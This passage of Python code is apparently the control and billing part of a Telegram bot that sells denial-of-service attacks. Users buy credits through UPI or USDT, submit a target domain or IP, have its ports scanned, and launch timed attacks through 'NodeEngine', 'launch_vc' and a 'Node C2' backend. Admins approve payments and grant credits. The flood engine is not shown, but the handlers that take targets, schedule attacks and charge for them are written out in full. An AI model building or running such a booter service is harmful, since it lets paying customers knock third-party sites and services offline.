        e = NodeEngine(node_set, "http://%s" % host if not _is_ip(host) else host, dur)
        with _STATE_LOCK: _STATE[c.from_user.id] = e
        send_card(c.message.chat.id,
                  "<h3>🔥 <b>Node engine</b></h3><p>Set <b>%s</b> · %ss</p>" % (node_set, dur),
                  kb=kb_main())
        return
    try:
        e = launch(ip, port, dur, _url_for(host))
    except Exception as ex:
        return q("launch fail: <code>%s</code>" % ex, c.message)
    with _STATE_LOCK: _STATE[c.from_user.id] = e
    send_card(c.message.chat.id, card_running(e), kb=kb_main())
    threading.Thread(target=stream_updates, args=(c.message.chat.id, c.from_user.id, e),
                     daemon=True).start()

@bot.callback_query_handler(func=lambda c: c.data.startswith("vcs_"))
def cb_vc_sec(c):
    _cb(c)
    try: _, sec, ip = c.data.split("_", 2)
    except ValueError: return
    sec, ip = int(sec), ip
    e = launch_vc(ip, 50000, sec)
    with _STATE_LOCK: _STATE[c.from_user.id] = e
    send_card(c.message.chat.id, card_vc(ip, 50000, sec), kb=kb_main())
    threading.Thread(target=stream_vc, args=(c.message.chat.id, c.from_user.id, e),
                     daemon=True).start()

@bot.callback_query_handler(func=lambda c: c.data.startswith("vcx_"))
def cb_vc_custom(c):
    _cb(c)
    try: ip = c.data.split("_", 1)[1]
    except IndexError: return
    msg = q("Seconds bhejo (5–600).", c.message)
    if msg: bot.register_next_step_handler(msg, step_vc_custom, ip)


# ---------------- CREDITS / PLANS / PAY callbacks ----------------
@bot.callback_query_handler(func=lambda c: c.data == "credits")
def cb_credits(c):
    _cb(c); q(card_credits(c.from_user.id), c.message, kb=kb_main(c.from_user.id))

@bot.callback_query_handler(func=lambda c: c.data == "plans")
def cb_plans(c):
    _cb(c); send_card(c.message.chat.id, card_plans_short(), kb=kb_plans())

@bot.callback_query_handler(func=lambda c: c.data == "invite")
def cb_invite(c):
    _cb(c)
    c2 = db(); r = c2.execute("SELECT ref_count FROM users WHERE uid=?", (c.from_user.id,)).fetchone(); c2.close()
    q(card_invite(c.from_user.id, c.from_user.username or "user", int(r[0] if r else 0)),
      c.message, kb=kb_main(c.from_user.id))

@bot.callback_query_handler(func=lambda c: c.data == "home")
def cb_home(c):
    _cb(c)
    send_card(c.message.chat.id, card_main(c.from_user.id), kb=kb_main(c.from_user.id))

@bot.callback_query_handler(func=lambda c: c.data.startswith("buy_"))
def cb_buy(c):
    _cb(c)
    key = c.data.split("_", 1)[1]
    if key not in PLANS: return
    title, inr, usdt, cred, note = PLANS[key]
    body = ("<h3>💠 <b>%s</b> — %d credits</h3>"
            "<p>💰 <b>₹%d</b> INR　·　<b>%.2f</b> USDT</p>"
            "<blockquote>Payment method chuno ↓</blockquote>" % (title, cred, inr, usdt))
    send_card(c.message.chat.id, body, kb=_kb([
        [("💸 UPI", "pay_upi_%s" % key, "success"), ("🟡 Binance USDT", "pay_binance_%s" % key, "primary")],
        [("⬅️ Plans", "plans", "primary"), ("🏠 Menu", "home", "success")],
    ]))

@bot.callback_query_handler(func=lambda c: c.data.startswith("pay_upi_") or c.data.startswith("pay_binance_"))
def cb_pay_method(c):
    _cb(c)
    method, key = c.data.split("_", 2)[1], c.data.split("_", 2)[2]
    if key not in PLANS: return
    send_card(c.message.chat.id, card_pay(key, method), kb=kb_pay(method, key))

@bot.callback_query_handler(func=lambda c: c.data.startswith("pay_send_"))
def cb_pay_send(c):
    _cb(c)
    method, key = c.data.split("_", 2)[1], c.data.split("_", 2)[2]
    if key not in PLANS: return
    msg = q("📸 <b>Screenshot bhejo</b> (payment proof image)\n"
            "uske baad TXN/UTR number.", c.message)
    if msg:
        bot.register_next_step_handler(msg, step_payment_photo, method, key)

def step_payment_photo(m, method, key):
    """Receive screenshot (photo/document) then ask TXN/UTR."""
    uid = m.from_user.id
    if not m.photo and not m.document:
        return q("⚠️ Screenshot (photo) bhejo.", m)
    file_id = (m.photo[-1].file_id if m.photo else m.document.file_id)
    q("✅ Screenshot mil gaya.\nAb <b>TXN / UTR</b> number bhejo:", m)
    bot.register_next_step_handler(m, step_payment_txn, method, key, m.from_user.id, m.chat.id, file_id)

def step_payment_txn(m, method, key, uid, chat_id, file_id):
    txn = (m.text or "").strip()
    if not txn or len(txn) < 4:
        return q("⚠️ Valid TXN / UTR bhejo (min 4 chars).", m)
    title, inr, usdt, cred, note = PLANS[key]
    amount = inr if method == "upi" else usdt
    c = db()
    cur = c.execute("INSERT INTO orders(uid,uname,plan,amount,method,txn,ss,status,ts) VALUES(?,?,?,?,?,?,?,?,?)",
                    (uid, m.from_user.username or m.from_user.full_name or "user", key, int(round(amount)),
                     method, txn, file_id, "pending", int(time.time())))
    oid = cur.lastrowid; c.commit(); c.close()
    q("🧾 <b>Order #%d bhej diya gaya!</b>\nPlan: <b>%s</b> · %d credits\n"
      "TXN: <code>%s</code>\n<blockquote>Admin verify karega — turant credits add ho jayenge.</blockquote>"
      % (oid, title, cred, txn), m, kb=kb_main(uid))
    # notify admins
    rows = list(admin_list())
    ids = set(OWNER_IDS) | {r[0] for r in rows} | {ADMIN_ID}
    for aid in ids:
        try:
            bot.send_photo(aid, file_id, caption=card_order(oid, key, int(round(amount)),
                          method, txn, uid, m.from_user.username or "user", int(time.time())),
                           parse_mode="HTML", reply_markup=kb_admin_order(oid))
        except Exception:
            try: send_card(aid, card_order(oid, key, int(round(amount)), method, txn,
                                           uid, m.from_user.username or "user", int(time.time())),
                           kb=kb_admin_order(oid))
            except Exception: pass

# ---------------- ADMIN callbacks ----------------
def _adm_guard(c):
    if not is_admin(c.from_user.id):
        _cb(c); q("⛔ Admin only.", c.message); return False
    return True

@bot.callback_query_handler(func=lambda c: c.data == "admin_open")
def cb_admin_open(c):
    _cb(c)
    if not _adm_guard(c): return
    send_card(c.message.chat.id, card_admin(), kb=kb_admin_menu())

@bot.callback_query_handler(func=lambda c: c.data == "adm_pending")
def cb_adm_pending(c):
    _cb(c)
    if not _adm_guard(c): return
    c2 = db()
    rows = c2.execute("SELECT oid,uid,uname,plan,amount,method,txn,ts FROM orders WHERE status='pending' ORDER BY ts").fetchall()
    c2.close()
    if not rows:
        return send_card(c.message.chat.id, "<h3>⏳ Pending</h3><blockquote>Koi pending order nahi.</blockquote>",
                         kb=kb_admin_menu())
    for oid, uid, uname, plan, amount, method, txn, ts in rows:
        try:
            bot.send_photo(c.message.chat.id, txn if txn.startswith("Ag") else txn,
                           caption=card_order(oid, plan, amount, method, txn, uid, uname, ts),
                           parse_mode="HTML", reply_markup=kb_admin_order(oid))
        except Exception:
            send_card(c.message.chat.id, card_order(oid, plan, amount, method, txn, uid, uname, ts),
                      kb=kb_admin_order(oid))

@bot.callback_query_handler(func=lambda c: c.data.startswith("adm_ok_") or c.data.startswith("adm_no_"))
def cb_adm_decide(c):
    _cb(c)
    if not _adm_guard(c): return
    ok = c.data.startswith("adm_ok_")
    oid = int(c.data.split("_")[-1])
    c2 = db()
    row = c2.execute("SELECT uid,plan,amount,method,txn,ss,status FROM orders WHERE oid=?", (oid,)).fetchone()
    if not row:
        c2.close(); return q("Order nahi mila.", c.message)
    uid, plan, amount, method, txn, ss, status = row
    if status != "pending":
        c2.close(); return q("Already %s." % status, c.message)
    c2.execute("UPDATE orders SET status=?, decided_by=?, decided_ts=? WHERE oid=?",
               ("approved" if ok else "rejected", c.from_user.id, int(time.time()), oid))
    c2.commit(); c2.close()
    if ok:
        cred = PLANS.get(plan, ("", 0, 0, 0, ""))[3]
        add_credits(uid, cred)
        try: bot.send_message(uid, _wrap_quote("✅ <b>Payment approved!</b>\nOrder #%d — <b>+%d credits</b> added.\nPlan: %s" % (oid, cred, PLANS.get(plan, (plan,))[0])), parse_mode="HTML")
        except Exception: pass
    else:
        try: bot.send_message(uid, _wrap_quote("❌ <b>Payment rejected</b> — Order #%d.\nScreenshot/TXN check karke dobara bhejo." % oid), parse_mode="HTML")
        except Exception: pass
    q("✅ Order #%d %s." % (oid, "approved" if ok else "rejected"), c.message)

@bot.callback_query_handler(func=lambda c: c.data == "adm_users")
def cb_adm_users(c):
    _cb(c)
    if not _adm_guard(c): return
    c2 = db(); rows = c2.execute("SELECT uid,uname,credits FROM users ORDER BY ts DESC LIMIT 15").fetchall(); c2.close()
    body = "".join("<p><code>%s</code> — %s — <b>%d cr</b></p>" % (u, n or "-", cr) for u, n, cr in rows) or "<p>None</p>"
    send_card(c.message.chat.id, "<h3>👥 <b>Latest Users</b></h3>" + body, kb=kb_admin_menu())

@bot.callback_query_handler(func=lambda c: c.data == "adm_stats")
def cb_adm_stats(c):
    _cb(c)
    if not _adm_guard(c): return
    u, cr, sp = stat_users(); pn, pa = stat_orders("pending"); an, aa = stat_orders("approved")
    send_card(c.message.chat.id,
              "<h3>📊 <b>Stats</b></h3><p>👥 Users <b>%d</b></p>"
              "<p>⚡ Credits <b>%d</b> · Spent <b>%d</b></p>"
              "<p>⏳ Pending <b>%d</b> (₹%d) · ✅ Approved <b>%d</b> (₹%d)</p>"
              % (u, cr, sp, pn, pa, an, aa), kb=kb_admin_menu())

@bot.callback_query_handler(func=lambda c: c.data == "adm_add")
def cb_adm_add(c):
    _cb(c)
    if not _adm_guard(c): return
    msg = q("➕ <code>uid credits</code> bhejo — example: <code>123456789 50</code>", c.message)
    if msg: bot.register_next_step_handler(msg, step_adm_edit, 1)

@bot.callback_query_handler(func=lambda c: c.data == "adm_deduct")
def cb_adm_deduct(c):
    _cb(c)
    if not _adm_guard(c): return
    msg = q("➖ <code>uid credits</code> bhejo — example: <code>123456789 20</code>", c.message)
    if msg: bot.register_next_step_handler(msg, step_adm_edit, -1)

def step_adm_edit(m, sign):
    parts = (m.text or "").split()
    if len(parts) < 2 or not parts[0].isdigit() or not parts[1].lstrip("-").isdigit():
        return q("Format: <code>uid credits</code>", m)
    uid, n = int(parts[0]), int(parts[1]) * sign
    bal = add_credits(uid, n)
    q("✅ <code>%s</code> → %s %d credits. Balance: <b>%d</b>" % (uid, "+" if n >= 0 else "-", abs(n), bal), m)
    try: bot.send_message(uid, _wrap_quote("⚡ <b>%+d credits</b> aapke wallet me. Balance: <b>%d</b>" % (n, bal)), parse_mode="HTML")
    except Exception: pass

@bot.callback_query_handler(func=lambda c: c.data == "adm_bc")
def cb_adm_bc(c):
    _cb(c)
    if not _adm_guard(c): return
    msg = q("📢 Broadcast message bhejo (text):", c.message)
    if msg: bot.register_next_step_handler(msg, step_adm_broadcast)

def step_adm_broadcast(m):
    txt = (m.text or "").strip()
    if not txt: return
    c2 = db(); ids = [r[0] for r in c2.execute("SELECT uid FROM users").fetchall()]; c2.close()
    ok = 0
    for uid in ids:
        try:
            bot.send_message(uid, _wrap_quote(txt), parse_mode="HTML")
            ok += 1
            time.sleep(0.05)
        except Exception: pass
    q("📢 Broadcast done: <b>%d/%d</b> delivered." % (ok, len(ids)), m)


@bot.callback_query_handler(func=lambda c: True)
def cb_unknown(c):
    try: bot.answer_callback_query(c.id, "Unknown action")
    except Exception: pass

# ----- next-step handlers -----
def step_resolve(m):
    raw = (m.text or "").strip()
    ip, host, port = resolve(raw)
    if not ip:
        return q("❌ Resolve fail: <code>%s</code>" % raw, m)
    ports = scan_ports(ip) or [port or 80]
    if port and port not in ports:
        ports = [port] + ports
    send_card(m.chat.id, card_ports(ip, host, ports),
              kb=kb_ports(ip, host, ports), reply_to=m.message_id)

def step_custom_port(m, ip, host):
    try:
        port = int((m.text or "").strip()); assert 1 <= port <= 65535
    except Exception:
        return q("Invalid port.", m)
    send_card(m.chat.id, card_dur(ip, port, host),
              kb=kb_dur(ip, port, host), reply_to=m.message_id)

def step_vc_menu(m):
    parts = (m.text or "").split()
    if not parts:
        return q("Kuch bhejo: <code>ip port sec</code>", m)
    ip, host, _ = resolve(parts[0])
    if not ip:
        return q("❌ Resolve fail.", m)
    port = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 50000
    dur = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 60
    e = launch_vc(ip, port, dur)
    with _STATE_LOCK: _STATE[m.from_user.id] = e
    send_card(m.chat.id, card_vc(ip, port, dur), kb=kb_main(), reply_to=m.message_id)
    threading.Thread(target=stream_vc, args=(m.chat.id, m.from_user.id, e), daemon=True).start()

def step_vc_custom(m, ip):
    try:
        sec = int((m.text or "").strip()); assert 5 <= sec <= MAX_DURATION
    except Exception:
        return q("Invalid duration.", m)
    e = launch_vc(ip, 50000, sec)
    with _STATE_LOCK: _STATE[m.from_user.id] = e
    send_card(m.chat.id, card_vc(ip, 50000, sec), kb=kb_main(), reply_to=m.message_id)
    threading.Thread(target=stream_vc, args=(m.chat.id, m.from_user.id, e), daemon=True).start()

@bot.message_handler(func=lambda m: True)
def any_msg(m):
    react(m)
    txt = (m.text or "").strip()
    if not txt:
        return
    if _URL_RE.match(txt) or _IP_RE.match(txt) or ("." in txt and " " not in txt):
        return step_resolve(m)
    q("Use /start ya /help. Attack ke liye /attack target.com", m)

# ==============================================================================
#  11. RUN
# ==============================================================================
def main():
    try: mp.set_start_method("fork")
    except RuntimeError: pass
    print("=" * 60)
    print("  %s v10.0  —  ONLINE (credits + admin + verify)" % BOT_NAME)
    print("  Dev/Owner : %s" % DEV)
    print("  Rich API  : %s | Node C2: %s" % (USE_RICH, os.path.isdir(C2_DIR)))
    print("  Engine    : %d procs × %d workers/layer, %d layers" %
          (ATTACK_PROCESSES, WORKERS_PER_LAYER, len(ALL_LAYERS)))
    print("=" * 60)
    while True:
        try:
            bot.infinity_polling(timeout=30, long_polling_timeout=30)
        except Exception as e:
            print("polling error:", e)
            time.sleep(5)

if __name__ == "__main__":
    main()
